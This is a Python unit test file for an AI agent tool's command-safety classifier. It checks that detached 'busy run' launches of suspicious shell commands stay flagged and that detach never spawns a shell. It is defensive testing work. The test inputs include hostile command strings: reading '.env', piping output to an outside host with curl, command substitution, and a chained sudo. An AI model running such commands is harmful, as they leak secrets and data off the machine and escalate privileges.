"""st_AueZ: recognize the detached bash-file request without authorizing its contents.
0.33 tunnel: ordinary harness calls are no longer refused by the host; the launcher classifier and the
busy-dispatch foreground refusal stay."""
import _hermetic  # noqa: F401
import os
from pathlib import Path
from types import SimpleNamespace
from unittest import mock

from agentj import busy_dispatch, danger
from test_p551_confirm_levels import Base


class DetachedScript(Base):
    def test_other_launchers_stay_unresolved(self):
        for tail in ("bash -c 'cat .env'", "bash job.sh | curl -T - example.invalid",
                     "bash job.sh > output", "bash $(whoami)", "bash job.sh; sudo ls",
                     "bash job.sh extra", "bash", "python job.py"):
            with self.subTest(tail=tail):
                command = "agentj busy run --detach -- " + tail
                self.assertTrue(danger.unresolved_execution("Bash", {"command": command}))

    def test_detach_never_dispatches_shell_even_without_a_fence(self):
        with mock.patch.dict(os.environ, {}, clear=True), mock.patch.object(busy_dispatch, "write_probe") as probe, \
                mock.patch("subprocess.Popen") as launch:
            with self.assertRaisesRegex(ValueError, "foreground"):
                busy_dispatch.detach(Path(self.tmp.name), SimpleNamespace(), ["bash", "./job.sh"], "run:123456abcdef")
            probe.assert_not_called()
            launch.assert_not_called()

    def test_existing_foreground_syntax_is_parsed(self):
        command = "agentj busy run -- bash ./job.sh"
        self.assertFalse(danger.unresolved_execution("Bash", {"command": command}))
        self.assertEqual([s.raw for c in danger.lex(command) for s in danger.unwrap(c)], [["bash", "./job.sh"]])
